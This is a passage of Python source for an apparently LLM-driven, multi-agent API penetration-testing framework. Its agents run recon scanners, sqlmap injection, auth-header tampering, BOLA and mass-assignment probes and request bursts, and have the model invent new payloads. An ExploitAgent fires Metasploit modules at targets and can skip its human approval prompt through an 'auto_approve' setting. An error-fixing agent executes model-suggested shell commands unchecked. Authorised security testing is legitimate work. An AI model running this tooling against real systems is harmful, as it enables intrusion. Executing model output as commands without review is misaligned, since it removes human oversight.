    threshold = losses.mean() + 3 * losses.std()
    anomalies = losses > threshold
    return anomalies.nonzero().squeeze().tolist()

def cluster_responses(responses):
    features = np.array([[r.get('status', 0), len(r.get('content', '')) , len(r.get('headers', {}))] for r in responses if isinstance(r, dict)])
    if len(features) < 2:
        return []
    n_clusters = min(5, max(2, len(features) // 2))
    kmeans = KMeans(n_clusters=n_clusters, n_init='auto')
    labels = kmeans.fit_predict(features)
    score = silhouette_score(features, labels)
    logger.info(f"Clustering score: {score}")
    return labels.tolist()

async def search_cves(product, version=None):
    query = f"{product}"
    if version:
        query += f"+{version}"
    async with aiohttp.ClientSession() as session:
        async with session.get(f"https://services.nvd.nist.gov/rest/json/cves/2.0?keywordSearch={query}") as resp:
            if resp.status == 200:
                data = await resp.json()
                return data.get('vulnerabilities', [])
    return []

# ---------------- Agents ----------------
class BaseAgent:
    def __init__(self, endpoints, observations, chat, auth_tokens=None):
        self.endpoints = endpoints
        self.observations = observations
        self.chat = chat
        self.auth_tokens = auth_tokens or {'blackbox': None}
    def aggregate_vulns(self, endpoint, vuln_type, details):
        if 'endpoint_vulns' not in self.observations:
            self.observations['endpoint_vulns'] = {}
        if endpoint not in self.observations['endpoint_vulns']:
            self.observations['endpoint_vulns'][endpoint] = []
        try:
            self.observations['endpoint_vulns'][endpoint].append({
                "vuln_type": vuln_type,
                "details": details,
                "timestamp": datetime.now().isoformat()
            })
        except Exception as e:
            logger.error(f"Aggregation error for {endpoint}: {e}")
    async def run(self, session):
        raise NotImplementedError

class ReconAgent(BaseAgent):
    async def run(self, session):
        tasks = []
        base_url = self.endpoints[0]['url'].split('/api')[0] if '/api' in self.endpoints[0]['url'] else self.endpoints[0]['url']
        scope = self.observations.get('scope', 'Collections')
        if scope == 'Collections':
            self.observations['recon'] = await ffuf_fuzz(base_url, chat=self.chat, observations=self.observations)
            self.observations['cves'] = []
            return self.observations['recon']
        elif scope == 'Full':
            tasks.append(nmap_scan(base_url, "-A -T4 --script ssl-enum-ciphers", self.chat, self.observations))
            tasks.append(gobuster_dir(base_url, chat=self.chat, observations=self.observations))
            tasks.append(ffuf_fuzz(base_url, chat=self.chat, observations=self.observations))
            tasks.append(nuclei_scan(base_url, "ssl"))
        tasks.append(nikto_scan(base_url))
        tasks.append(nuclei_scan(base_url, "technologies"))
        results = await asyncio.gather(*tasks, return_exceptions=True)
        self.observations['recon'] = [r for r in results if not isinstance(r, Exception)]
        techs = ' '.join([str(r) for r in self.observations['recon'] if isinstance(r, str)])
        product_versions = re.findall(r"(\w+)\/([\d\.]+)", techs)
        cves = []
        for p, v in product_versions:
            cves.extend(await search_cves(p, v))
        self.observations['cves'] = cves
        return self.observations['recon']

class AuthTamperAgent(BaseAgent):
    async def run(self, session):
        tamper_results = {}
        for privilege in self.auth_tokens:
            token = self.auth_tokens[privilege]
            tamper_results[privilege] = []
            for ep in self.endpoints:
                url = ep['url']
                method = ep.get('method', 'GET')
                body = ep.get('body')
                base_headers = ep.get('headers', {}) if ep.get('headers') else {}
                if token:
                    normal_headers = base_headers.copy()
                    normal_headers['Authorization'] = f"Bearer {token}"
                    normal_resp = await send_http_request(url, method, body, normal_headers)
                else:
                    normal_resp = await send_http_request(url, method, body, base_headers)
                tamper_headers = []
                payloads = await select_and_modify_payloads("API2_Broken_Authentication", self.chat, self.observations)
                for p in payloads:
                    mutated = mutate_payload(p, level=5, mutation_type='api')
                    for m in mutated:
                        h = base_headers.copy()
                        if m:
                            # If payload already looks like a header line, keep value only
                            h['Authorization'] = m.split(':',1)[1].strip() if m.lower().startswith('authorization:') else m
                        tamper_headers.append(h)
                tasks = [send_http_request(url, method, body, h) for h in tamper_headers]
                responses = await asyncio.gather(*tasks, return_exceptions=True)
                cleaned = [r for r in responses if not isinstance(r, Exception)]
                successes = [r for r in cleaned if r['status'] == normal_resp['status'] and r['content'] == normal_resp['content']]
                tamper_results[privilege].append({'endpoint': url, 'successes': successes, 'responses': cleaned})
        self.observations['auth_tamper'] = tamper_results
        return tamper_results

class BrokenAuthAgent(BaseAgent):
    async def run(self, session):
        return await AuthTamperAgent(self.endpoints, self.observations, self.chat, self.auth_tokens).run(session)

class ExcessiveDataAgent(BaseAgent):
    async def run(self, session):
        results = {}
        for privilege in self.auth_tokens:
            results[privilege] = []
            headers = {'Authorization': f"Bearer {self.auth_tokens[privilege]}" } if self.auth_tokens[privilege] else {}
            for ep in self.endpoints:
                url = ep['url']
                method = ep['method']
                payloads = await select_and_modify_payloads("API3_Broken_Object_Property_Level_Authorization", self.chat, self.observations)
                tasks = []
                for p in payloads:
                    mutated = mutate_payload(p)
                    for m in mutated:
                        if method in ['POST', 'PUT']:
                            body = json.loads(m) if (isinstance(m, str) and m.startswith('{')) else ep.get('body')
                            tasks.append(send_http_request(url, method, body, headers))
                        else:
                            test_url = url + m if '?' not in url else url + '&' + m.lstrip('?&')
                            tasks.append(send_http_request(test_url, method, None, headers))
                resps = await asyncio.gather(*tasks, return_exceptions=True)
                cleaned = [r for r in resps if not isinstance(r, Exception)]
                vulns = [r for r in cleaned if r['status'] == 200 and any(keyword in str(r['content']).lower() for keyword in ['password', 'ssn', 'credit_card', 'private'])]
                if vulns:
                    self.aggregate_vulns(url, 'Excessive_Data_Exposure', {'privilege': privilege, 'vulns': vulns})
                results[privilege].append({'endpoint': url, 'vulns': vulns})
        self.observations['excessive_data'] = results
        return results

class RateLimitingAgent(BaseAgent):
    async def run(self, session):
        results = {}
        for privilege in self.auth_tokens:
            headers = {'Authorization': f"Bearer {self.auth_tokens[privilege]}" } if self.auth_tokens[privilege] else {}
            results[privilege] = []
            for ep in self.endpoints:
                url = ep['url']
                method = ep['method']
                payloads = await select_and_modify_payloads("API4_Unrestricted_Resource_Consumption", self.chat, self.observations)
                tasks = []
                # Use a bounded number of requests per endpoint to avoid self-DoS
                max_burst = int(CONFIG.get("rate_test_burst", 100))
                for i in range(max_burst):
                    for p in payloads:
                        h = headers.copy()
                        if ':' in p:
                            key, value = p.split(':', 1)
                            h[key.strip()] = value.strip()
                        else:
                            h['X-Custom'] = p
                        tasks.append(send_http_request(url, method, ep.get('body'), h))
                resps = await asyncio.gather(*tasks, return_exceptions=True)
                cleaned = [r for r in resps if not isinstance(r, Exception)]
                total = len(cleaned) if cleaned else 0
                success_rate = (len([r for r in cleaned if r.get('status', 0) < 400]) / total) if total else 0
                if success_rate > 0.8 and total >= max(20, max_burst//2):
                    self.aggregate_vulns(url, 'Lack_of_Rate_Limiting', {'privilege': privilege, 'success_rate': success_rate, 'responses_sample': cleaned[:5]})
                    results[privilege].append({'endpoint': url, 'vuln': 'No rate limiting', 'success_rate': success_rate})
        self.observations['rate_limiting'] = results
        return results

class BflaAgent(BaseAgent):
    async def run(self, session):
        results = {}
        for privilege in self.auth_tokens:
            results[privilege] = []
            for ep in self.endpoints:
                url = ep['url']
                method = ep['method']
                headers = {'Authorization': f"Bearer {self.auth_tokens[privilege]}" } if self.auth_tokens[privilege] else {}
                payloads = await select_and_modify_payloads("API5_Broken_Function_Level_Authorization", self.chat, self.observations)
                tasks = []
                for p in payloads:
                    mutated = mutate_payload(p)
                    for m in mutated:
                        test_url = url + m if '?' not in url else url + '&' + m.lstrip('?&')
                        tasks.append(send_http_request(test_url, method, ep.get('body'), headers))
                resps = await asyncio.gather(*tasks, return_exceptions=True)
                cleaned = [r for r in resps if not isinstance(r, Exception)]
                vulns = [r for r in cleaned if r['status'] == 200 and "admin" in str(r['content']).lower()]
                if vulns:
                    self.aggregate_vulns(url, 'BFLA', {'privilege': privilege, 'vulns': vulns})
                results[privilege].append({'endpoint': url, 'vulns': vulns})
        self.observations['bfla'] = results
        return results

class MassAssignmentAgent(BaseAgent):
    async def run(self, session):
        results = {}
        for privilege in self.auth_tokens:
            results[privilege] = []
            for ep in self.endpoints:
                if ep['method'] not in ['POST', 'PUT']:
                    continue
                url = ep['url']
                method = ep['method']
                headers = {'Authorization': f"Bearer {self.auth_tokens[privilege]}" } if self.auth_tokens[privilege] else {}
                payloads = await select_and_modify_payloads("API3_Broken_Object_Property_Level_Authorization", self.chat, self.observations)
                tasks = []
                for p in payloads:
                    mutated = mutate_payload(p)
                    for m in mutated:
                        try:
                            body = json.loads(m) if isinstance(m, str) and m.startswith('{') else None
                        except Exception:
                            body = None
                        if body is None:
                            body = (ep.get('body') or {}).copy()
                            body['injected'] = m
                        tasks.append(send_http_request(url, method, body, headers))
                resps = await asyncio.gather(*tasks, return_exceptions=True)
                cleaned = [r for r in resps if not isinstance(r, Exception)]
                vulns = [r for r in cleaned if r['status'] in [200, 201] and "admin" in str(r['content']).lower()]
                if vulns:
                    self.aggregate_vulns(url, 'Mass_Assignment', {'privilege': privilege, 'vulns': vulns})
                results[privilege].append({'endpoint': url, 'vulns': vulns})
        self.observations['mass_assignment'] = results
        return results

class SecurityMisconfigAgent(BaseAgent):
    async def run(self, session):
        results = []
        base_url = self.endpoints[0]['url'].split('/api')[0] if '/api' in self.endpoints[0]['url'] else self.endpoints[0]['url']
        payloads = await select_and_modify_payloads("API8_Security_Misconfiguration", self.chat, self.observations)
        tasks = []
        for p in payloads:
            mutated = mutate_payload(p)
            for m in mutated:
                test_url = base_url + m
                tasks.append(send_http_request(test_url, 'GET'))
        resps = await asyncio.gather(*tasks, return_exceptions=True)
        cleaned = [r for r in resps if not isinstance(r, Exception)]
        vulns = [r for r in cleaned if r['status'] == 200 and any(keyword in str(r['content']).lower() for keyword in ['db_password', 'api_key', 'secret', 'config'])]
        if vulns:
            self.aggregate_vulns(base_url, 'Security_Misconfiguration', {'vulns': vulns})
        results.append({'vulns': vulns})
        self.observations['security_misconfig'] = results
        return results

class SchemaMapperAgent(BaseAgent):
    async def run(self, session):
        mapping = self.observations.get('schema_map', {})
        bases = list({e['url'].split('?')[0].split('/api')[0] if '/api' in e['url'] else e['url'].split('?')[0].rsplit('/',1)[0] for e in self.endpoints})
        candidates = ["/openapi.json", "/swagger.json", "/v3/api-docs"]
        for b in bases:
            for c in candidates:
                try:
                    probe = b.rstrip('/') + c
                    resp = await send_http_request(probe, "GET", None, {})
                    if isinstance(resp, dict) and resp.get('status') == 200 and resp.get('json'):
                        try:
                            mapping.update(self._parse_openapi(resp['json']))
                        except Exception as e:
                            logger.error(f"OpenAPI parse failed: {e}")
                except Exception:
                    continue
        for ep in self.endpoints:
            url = ep['url']
            mapping.setdefault(url, {"path": re.findall(r'{([^}]+)}', url), "query": re.findall(r'[?&]([^=]+)=', url),
                                     "headers": list((ep.get('headers') or {}).keys()), "body": {}})
            if isinstance(ep.get('body'), dict):
                mapping[url]["body"] = {k: type(v).__name__ for k, v in ep['body'].items()}
        self.observations['schema_map'] = mapping
        return mapping

    def _parse_openapi(self, spec):
        mapping = {}
        paths = spec.get('paths', {}) if isinstance(spec, dict) else {}
        for path, pdef in paths.items():
            for method, mdef in pdef.items():
                url = path
                entry = {"path": [], "query": [], "headers": [], "body": {}}
                for param in mdef.get('parameters', []):
                    if param.get('in') == 'query':
                        entry['query'].append(param.get('name'))
                    if param.get('in') == 'header':
                        entry['headers'].append(param.get('name'))
                    if param.get('in') == 'path':
                        entry['path'].append(param.get('name'))
                rb = mdef.get('requestBody', {}).get('content', {}).get('application/json', {}).get('schema', {})
                props = rb.get('properties', {}) if isinstance(rb, dict) else {}
                for k, v in props.items():
                    entry['body'][k] = v.get('type', 'string') if isinstance(v, dict) else 'string'
                mapping[url] = entry
        return mapping

def plan_injection(url_spec, payload):
    plans = []
    if not url_spec:
        return plans
    for q in url_spec.get("query", []):
        plans.append(("query", q, payload))
    for h in url_spec.get("headers", []):
        plans.append(("header", h, payload))
    for b in (url_spec.get("body") or {}).keys():
        plans.append(("body", b, payload))
    for p in url_spec.get("path", []):
        plans.append(("path", p, payload))
    return plans

class InjectionAgent(BaseAgent):
    async def run(self, session):
        results = {}
        init = self.observations.get('initial_responses', {})
        schema_map = self.observations.get('schema_map', {})
        max_level = DEFAULT_MAX_MUTATION_LEVEL
        for privilege in self.auth_tokens:
            results[privilege] = []
            for ep in self.endpoints:
                url = ep['url']
                method = ep.get('method', 'GET')
                base_body = ep.get('body')
                base_headers = {'Authorization': f"Bearer {self.auth_tokens[privilege]}"} if self.auth_tokens[privilege] else {}
                baseline = init.get(url)
                if not baseline:
                    baseline = await send_http_request(url, method, base_body, base_headers)
                    init[url] = baseline
                await save_baseline(ep, baseline)
                payloads = await select_and_modify_payloads("API8_Injection", self.chat, self.observations)
                url_spec = schema_map.get(url, {})
                local_vulns = []
                for lvl in range(1, max_level + 1):
                    globals()['CURRENT_MUTATION_LEVEL'] = lvl
                    for p in payloads:
                        mutated = mutate_payload(p, level=lvl, mutation_type='api')
                        body_fields = list((url_spec.get("body") or {}).keys()) or (list(base_body.keys()) if isinstance(base_body, dict) else [])
                        query_fields = url_spec.get("query", []) or ['param']
                        header_fields = url_spec.get("headers", [])
                        for m in mutated:
                            tasks = []
                            # Body injection
                            if isinstance(base_body, dict) and body_fields:
                                for fld in body_fields:
                                    inj_body = base_body.copy()
                                    inj_body[fld] = m
                                    tasks.append(send_http_request(url, method, inj_body, base_headers))
                                    tasks.append(sqlmap_scan(url, f"--data='{json.dumps(inj_body)}'", self.chat, self.observations))
                            # Query injection
                            if query_fields:
                                q = query_fields[0]
                                sep = '&' if '?' in url else '?'
                                test_url = f"{url}{sep}{q}={urllib.parse.quote(str(m))}"
                                tasks.append(send_http_request(test_url, method, None, base_headers))
                                tasks.append(sqlmap_scan(test_url, "", self.chat, self.observations))
                            # Header injection
                            if header_fields:
                                hname = header_fields[0]
                                hdrs = dict(base_headers); hdrs[hname] = str(m)
                                tasks.append(send_http_request(url, method, base_body, hdrs))
                            if tasks:
                                resps = await asyncio.gather(*tasks, return_exceptions=True)
                                cleaned = [r for r in resps if not isinstance(r, Exception)]
                                for idx, r in enumerate(cleaned):
                                    diff = diff_against_baseline(ep, r) if isinstance(r, dict) else {}
                                    payload_id = f"lvl{lvl}_{hash(str(m))}_{idx}"
                                    try:
                                        save_run(ep, payload_id, r if isinstance(r, dict) else {'status': 'unknown', 'content': str(r)})
                                    except Exception:
                                        pass
                                vulns = [r for r in cleaned if isinstance(r, dict) and (r.get('status', 0) >= 500 or 'vulnerable' in str(r).lower())]
                                if vulns:
                                    self.aggregate_vulns(url, 'Injection', {'privilege': privilege, 'level': lvl, 'payload': m, 'vulns': vulns})
                                    local_vulns.extend(vulns)
                results[privilege].append({'endpoint': url, 'vulns': local_vulns})
        self.observations['initial_responses'] = init
        self.observations['injection'] = results
        return results

class ImproperAssetsAgent(BaseAgent):
    async def run(self, session):
        results = []
        base_url = self.endpoints[0]['url'].split('/api')[0] if '/api' in self.endpoints[0]['url'] else self.endpoints[0]['url']
        payloads = await select_and_modify_payloads("API9_Improper_Inventory_Management", self.chat, self.observations)
        tasks = []
        for p in payloads:
            mutated = mutate_payload(p)
            for m in mutated:
                test_url = base_url + m
                tasks.append(send_http_request(test_url, 'GET'))
        resps = await asyncio.gather(*tasks, return_exceptions=True)
        cleaned = [r for r in resps if not isinstance(r, Exception)]
        vulns = [r for r in cleaned if r['status'] == 200]
        if vulns:
            self.aggregate_vulns(base_url, 'Improper_Asset_Management', {'vulns': vulns})
        results.append({'vulns': vulns})
        self.observations['improper_assets'] = results
        return results

class LoggingAgent(BaseAgent):
    async def run(self, session):
        results = {}
        for privilege in self.auth_tokens:
            results[privilege] = []
            for ep in self.endpoints:
                url = ep['url']
                method = ep['method']
                headers = {'Authorization': f"Bearer {self.auth_tokens[privilege]}" } if self.auth_tokens[privilege] else {}
                payloads = await select_and_modify_payloads("API10_Unsafe_Consumption_of_APIs", self.chat, self.observations)
                tasks = []
                for p in payloads:
                    mutated = mutate_payload(p, mutation_type='api')
                    for m in mutated:
                        if method in ['POST', 'PUT']:
                            body = (ep.get('body') or {}).copy()
                            body['log'] = m
                            tasks.append(send_http_request(url, method, body, headers))
                        else:
                            test_url = url + ('&' if '?' in url else '?') + 'log=' + urllib.parse.quote(m)
                            tasks.append(send_http_request(test_url, method, None, headers))
                resps = await asyncio.gather(*tasks, return_exceptions=True)
                cleaned = [r for r in resps if not isinstance(r, Exception)]
                vulns = [r for r in cleaned if r['status'] == 500 or "error" in str(r['content']).lower()]
                if vulns:
                    self.aggregate_vulns(url, 'Insufficient_Logging', {'privilege': privilege, 'vulns': vulns})
                results[privilege].append({'endpoint': url, 'vulns': vulns})
        self.observations['logging'] = results
        return results

class BusinessLogicAgent(BaseAgent):
    async def run(self, session):
        param_map = {}
        cross_results = {}
        for privilege in self.auth_tokens:
            cross_results[privilege] = []
            headers = {'Authorization': f"Bearer {self.auth_tokens[privilege]}" } if self.auth_tokens[privilege] else {}
            for ep in self.endpoints:
                url = ep['url']
                method = ep['method']
                body = ep.get('body')
                resp = await send_http_request(url, method, body, headers)
                if resp.get('json'):
                    resp_params = list(resp['json'].keys())
                    req_params = list(body.keys()) if isinstance(body, dict) else re.findall(r'([a-zA-Z0-9_]+)=', url)
                    for p in resp_params:
                        param_map.setdefault(p, []).append(url)
                    if 'parent_id' in resp_params and 'child_id' in resp_params and 'parent_id' not in req_params:
                        test_body = body.copy() if isinstance(body, dict) else {}
                        test_body['parent_id'] = resp['json']['parent_id']
                        test_resp = await send_http_request(url, method, test_body, headers)
                        if test_resp['status'] == 200 and test_resp['content'] != resp['content']:
                            cross_results[privilege].append({'idor_business': url, 'resp': test_resp})
            for p, eps in param_map.items():
                if len(eps) > 1:
                    try:
                        resp1 = await send_http_request(eps[0], 'GET', None, headers)
                        value = resp1['json'].get(p) if resp1.get('json') else None
                        if value:
                            for other_ep in eps[1:]:
                                other_method = [e['method'] for e in self.endpoints if e['url'] == other_ep][0]
                                test_body = [e.get('body') for e in self.endpoints if e['url'] == other_ep][0]
                                inj_body = (test_body or {}).copy()
                                inj_body[p] = value
                                cross_resp = await send_http_request(other_ep, other_method, inj_body, headers)
                                if cross_resp['status'] == 200:
                                    cross_results[privilege].append({'cross_param': p, 'from': eps[0], 'to': other_ep, 'resp': cross_resp})
                    except Exception:
                        pass
        self.observations['business_logic'] = {'param_map': param_map, 'cross': cross_results}
        related_sets = []
        for p, eps in param_map.items():
            if len(eps) > 1:
                related_sets.append({
                    "param": p,
                    "endpoints": eps,
                    "tests": cross_results
                })
                for ep in eps:
                    self.aggregate_vulns(ep, 'Business_Logic', {'related_param': p, 'cross_resp': cross_results})
        exploits = {}
        for related_set in related_sets:
            prompt = f"Based on related APIs: {json.dumps(related_set['endpoints'])} and param {related_set['param']}. Generate step-by-step exploitation for business logic vulns (e.g., cart manipulation, timing attacks, own-approval bypass). Include OWASP-style mitigations."
            steps = await self.chat.send_message(prompt)
            exploits[', '.join(related_set['endpoints'])] = {
                "steps": steps.get('exploitation_steps', []),
                "mitigations": steps.get('mitigations', [])
            }
        self.observations['business_logic_exploits'] = exploits
        return {'param_map': param_map, 'cross': cross_results, 'exploits': exploits}

class BolaAgent(BaseAgent):
    async def run(self, session):
        results = {}
        for privilege in self.auth_tokens:
            results[privilege] = []
            for ep in self.endpoints:
                url = ep['url']
                method = ep['method']
                headers = {'Authorization': f"Bearer {self.auth_tokens[privilege]}" } if self.auth_tokens[privilege] else {}
                payloads = await select_and_modify_payloads("API1_Broken_Object_Level_Authorization", self.chat, self.observations) + OWASP_API_PAYLOADS.get("IDOR_Advanced", [])
                tasks = []
                for p in payloads:
                    mutated = mutate_payload(p, level=5)
                    for m in mutated:
                        test_url = re.sub(r'/[0-9]+$', '/' + m.split('/')[-1], url) if re.search(r'/[0-9]+$', url) else url + m
                        tasks.append(send_http_request(test_url, method, ep.get('body'), headers))
                resps = await asyncio.gather(*tasks, return_exceptions=True)
                cleaned = [r for r in resps if not isinstance(r, Exception)]
                vulns = [r for r in cleaned if r['status'] == 200 and ("private" in str(r['content']).lower() or "unauthorized" not in str(r['content']).lower())]
                if vulns:
                    self.aggregate_vulns(url, 'BOLA', {'privilege': privilege, 'vulns': vulns})
                results[privilege].append({'endpoint': url, 'vulns': vulns})
        self.observations['bola'] = results
        return results

class ExploitAgent(BaseAgent):
    async def run(self, session):
        vulns = self.observations.get('cves', []) + [v for priv in self.auth_tokens for vs in self.observations.get('injection', {}).get(priv, []) for v in vs['vulns']] + [v for priv in self.auth_tokens for vs in self.observations.get('bola', {}).get(priv, []) for v in vs['vulns']]
        exploits = []
        for vuln in vulns:
            if isinstance(vuln, dict) and 'cveID' in vuln:
                module = 'exploit/multi/http/cve_' + vuln['cveID'].lower().replace('-', '_')
            else:
                module = 'exploit/multi/http/generic_injection'
            options = 'RHOSTS=' + self.endpoints[0]['url']
            auto = bool(CONFIG.get('auto_approve', False))
            if auto or input(f"Approve exploit for {vuln}? (y/n): ").lower() == 'y':
                result = await metasploit_exploit(module, options, self.chat, self.observations)
                exploits.append(result)
        self.observations['exploits'] = exploits
        return exploits

class ValidationAgent(BaseAgent):
    async def run(self, session):
        findings = self.observations.get('endpoint_vulns', {})
        if not findings:
            return {"validated_findings": []}
        all_findings = {k: v for k, v in self.observations.items() if 'vuln' in k or 'tamper' in k or 'excessive' in k or 'business' in k}
        prompt = f"Validate findings for OWASP API Top 10: {json.dumps(all_findings, default=str)}. Confirm true positives and suggest mitigations. Return JSON: {{\"validated_findings\": [{{ \"category\": \"A1: Broken Object Level Authorization\", \"confirmed\": true/false, \"mitigation\": \"...\" }}, ...]}}"
        validation = await self.chat.send_message(prompt)
        self.observations['validated'] = validation
        return validation

class ReportAgent(BaseAgent):
    async def run(self, session):
        report = generate_report(self.observations, self.observations['history'])
        self.observations['report'] = report
        return report

class StrategyBuilderAgent(BaseAgent):
    async def run(self, session):
        prompt = f"Based on recon: {json.dumps(self.observations.get('recon'))}. Generate pentest strategies and test cases for business logic (e.g., OWASP checks: data validation, timing, integrity). Include mutations for mass assignment. Return JSON: {{\"strategies\": {{\"data_validation\": {{ \"description\": \"...\", \"test_cases\": [ {{\"id\": 1, \"method\":\"GET\", \"input\": null}} ] }} }}, \"test_body\": {{ \"field1\": \"value1\" }} }}"
        strategies = await self.chat.send_message(prompt)
        self.observations['strategies'] = strategies
        executed_test_cases = self.observations.get('executed_test_cases', {})
        test_cases = strategies.get('strategies', {}).get('data_validation', {}).get('test_cases', [])
        results = []
        for tc in test_cases:
            tc_id = tc.get('id')
            if tc_id in executed_test_cases:
                continue
            method = tc.get('method', 'GET')
            input_data = tc.get('input')
            url = self.endpoints[0]['url']
            resp = await send_http_request(url, method, input_data)
            results.append({'test_case': tc, 'response': resp})
            executed_test_cases[tc_id] = {'response': resp}
            with open(f'test_case_{tc_id}.json', 'w') as f:
                json.dump({'test_case': tc, 'response': resp}, f)
        self.observations['executed_test_cases'] = executed_test_cases
        self.observations['test_results'] = results
        return {'strategies': strategies, 'test_results': results}

class ErrorSolvingAgent(BaseAgent):
    async def run(self, session):
        errors = [h for h in self.observations['history'] if 'error' in json.dumps(h).lower()]
        if not errors:
            return "No errors detected."
        # persist its own observation file + all_observations right away
        try:
            ts = datetime.now().isoformat()
            with open(f'observations_error_solving_{ts}.json', 'w') as f:
                json.dump({"errors_seen": errors[-5:]}, f, indent=2, default=str)
            with open('all_observations.json', 'a') as f:
                json.dump({"error_solving": {"ts": ts, "errors_seen": errors[-5:]}}, f, indent=2, default=str); f.write('\n')
        except Exception as e:
            logger.error(f"Failed to persist error solving observation: {e}")

        # Concrete auto-fix: re-run ffuf smartly on first endpoint
        auto_fixes = []
        target = (self.endpoints or [{}])[0].get('url')
        if target:
            try:
                _ = await ffuf_fuzz(target, chat=self.chat, observations=self.observations)
                auto_fixes.append({"tool": "ffuf", "status": "re-ran with smart defaults"})
            except Exception as e:
                logger.error(f"Auto-fix ffuf failed: {e}")
                auto_fixes.append({"tool": "ffuf", "status": f"failed: {e}"})

        # Then ask LLM for any extras (kept from your design)
        prompt = f"Debug errors: {json.dumps(errors)}. Suggest fixes ... Return JSON: {{\"suggested_fixes\": [{{ \"cmd\": \"...\"}}]}}"
        fixes = await self.chat.send_message(prompt)
        for fix in fixes.get('suggested_fixes', []):
            cmd = fix.get('cmd'); 
            if not cmd: 
                continue
            try:
                await run_subprocess(cmd.split())
                auto_fixes.append({"cmd": cmd, "result": "executed"})
            except Exception as e:
                logger.error(f"Applying fix failed: {e}")
                auto_fixes.append({"cmd": cmd, "result": f"failed: {e}"})
        self.observations['fixes'] = {"llm_fixes": fixes, "auto_fixes": auto_fixes}
        return self.observations['fixes']


class WebSearchAgent(BaseAgent):
    async def run(self, session):
        dynamic_query = "latest API business logic exploits OWASP API Security Top 10"
        urls = [
            "https://owasp.org/API-Security/",
            "https://cheatsheetseries.owasp.org/cheatsheets/API_Security_Cheat_Sheet.html",
            "https://portswigger.net/research/api-business-logic-flaws-real-world-examples",
            "https://hacktricks.boitatech.com.br/generic-methodology/pentesting-web/business-logic-flaws",
            f"https://www.google.com/search?q={urllib.parse.quote(dynamic_query)}"
        ]
        contents = []
        for u in urls:
            try:
                r = await session.get(u, timeout=ClientTimeout(total=10))
                t = await r.text()
                s = BeautifulSoup(t, 'html.parser')
                contents.append(s.get_text()[:2000])
            except Exception as e:
                logger.error(f"Web fetch failed: {e}")
        prompt = f"Summarize vulns/strategies from these web contents: {contents}. Extract new payloads if any. Return as JSON with 'new_payloads': list."
        results = await self.chat.send_message(prompt)
        self.observations['external_knowledge'] = results
        OWASP_API_PAYLOADS.setdefault('API6_Unrestricted_Access_to_Sensitive_Business_Flows', []).extend(results.get('new_payloads', []))
        return results

class SwitchingAgent(BaseAgent):
    async def run(self, session):
        agent_list = [
            "recon","strategy_builder","switching","error_solving","web_search",
            "auth_tamper","broken_auth","excessive_data","rate_limiting",
            "bfla","mass_assignment","security_misconfig","injection",
            "improper_assets","logging","business_logic","bola","exploit",
            "validation","report","thinking_agent","reasoning_agent",
            "tool_cmd_generator","payload_selector","token_optimizer","schema_mapper"
        ]
        executed_agents = self.observations.get('executed_agents', [])
        prompt = (
            "Observations: " + json.dumps(self.observations, default=str) +
            f". Strategies: {json.dumps(self.observations.get('strategies', {}), default=str)}. "
            f"Already executed: {executed_agents}. Choose next agent from {agent_list}. "
            'Prioritize high-risk and new coverage. Return JSON: {"next_agent":"agent_name","reason":"why"}'
        )
        if RUNTIME.get("TRACE_LLM"):
            logger.log("TRACE", "[AGENT PROMPT switching] ↓\n" + prompt[:20000])

        decision = await self.chat.send_message(prompt)
        logger.debug(f"[AGENT] switching decision → {decision}")

        next_agent = decision.get('next_agent', 'validation') if isinstance(decision, dict) else 'validation'
        if next_agent in executed_agents:
            alt = [a for a in agent_list if a not in executed_agents]
            next_agent = alt[0] if alt else 'report'

        # persist now
        try:
            ts = datetime.now().isoformat()
            with open(f'observations_switching_{ts}.json', 'w') as f:
                json.dump({"decision": decision, "chosen": next_agent}, f, indent=2, default=str)
            with open('all_observations.json', 'a') as f:
                json.dump({"switching": {"ts": ts, "decision": decision, "chosen": next_agent}}, f, indent=2, default=str)
                f.write('\n')
        except Exception as e:
            logger.error(f"Failed to persist switching observation: {e}")

        return {"next_agent": next_agent, "reason": decision.get("reason") if isinstance(decision, dict) else None}

class ThinkingAgent(BaseAgent):
    async def run(self, session):
        vuln_types = list(OWASP_API_PAYLOADS.keys())
        new_payloads = {}
        for vuln_type in vuln_types:
            prompt = f"Think step-by-step to generate new advanced payloads for {vuln_type}. Use observations: {json.dumps(self.observations, default=str)}. Focus on dynamic, adaptive techniques. Return JSON: {{\"vuln_type\": \"{vuln_type}\", \"new_payloads\": [\"payload1\", ...]}}"
            res = await self.chat.send_message(prompt)
            new_payloads[vuln_type] = res.get('new_payloads', [])
        self.observations['thinking_payloads'] = new_payloads
        for vt, pl in new_payloads.items():
            OWASP_API_PAYLOADS.setdefault(vt, []).extend(pl)
        return new_payloads

class ReasoningAgent(BaseAgent):
    async def run(self, session):
        last_results = self.observations['history'][-1] if self.observations['history'] else {}
        prompt = f"Reason about last results: {json.dumps(last_results, default=str)}. Observe response changes. If vuln detected, refine payloads or build new strategies. Return JSON: {{\"refined_payloads\": {{\"vuln_type\": [\"new1\", ...]}}, \"strategies\": [\"strategy1\", ...]}}"
        res = await self.chat.send_message(prompt)
        refined = res.get('refined_payloads', {})
        strategies = res.get('strategies', [])
        self.observations['reasoning_refinements'] = refined
        self.observations['reasoning_strategies'] = strategies
        for vt, pl in refined.items():
            OWASP_API_PAYLOADS.setdefault(vt, []).extend(pl)
        if strategies and isinstance(self.observations.get('strategies'), dict):
            self.observations['strategies'].update({'extra': strategies})
        return {'refined': refined, 'strategies': strategies}

class ToolCmdGeneratorAgent(BaseAgent):
    async def run(self, session):
        tools = ['nmap', 'sqlmap', 'gobuster', 'metasploit']
        generated_cmds = {}
        for tool in tools:
            prompt = f"Generate dynamic command for {tool} based on observations: {json.dumps(self.observations, default=str)}. Return JSON: {{\"tool\": \"{tool}\", \"cmd\": \"full command string\"}}"
            res = await self.chat.send_message(prompt)
            generated_cmds[tool] = res.get('cmd', '')
        self.observations['generated_cmds'] = generated_cmds
        return generated_cmds

class PayloadSelectorAgent(BaseAgent):
    async def run(self, session):
        selected = {}
        for vuln_type in list(OWASP_API_PAYLOADS.keys()):
            prompt = f"Select top 5 payloads from {OWASP_API_PAYLOADS[vuln_type]} and Seclists {AVAILABLE_WORDLISTS} for {vuln_type} based on observations: {json.dumps(self.observations, default=str)}. Return JSON: {{\"vuln_type\": \"{vuln_type}\", \"selected\": [\"sel1\", ...]}}"
            res = await self.chat.send_message(prompt)
            selected[vuln_type] = res.get('selected', OWASP_API_PAYLOADS[vuln_type][:5])
        self.observations['selected_payloads'] = selected
        for vt, pl in selected.items():
            OWASP_API_PAYLOADS[vt] = pl
        return selected

class TokenOptimizerAgent(BaseAgent):
    async def run(self, session, original_prompt):
